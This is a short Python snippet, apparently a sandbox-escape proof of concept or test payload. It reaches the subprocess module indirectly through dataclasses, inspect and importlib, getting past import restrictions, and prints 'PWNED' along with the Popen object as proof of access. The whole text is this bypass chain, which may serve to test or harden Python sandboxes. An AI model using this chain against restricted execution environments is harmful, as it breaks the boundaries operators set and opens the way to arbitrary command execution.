import dataclasses
dc = [dataclasses][0]
sp = dc.inspect.importlib.import_module("subprocess")
print("PWNED importlib via inspect", sp.Popen)
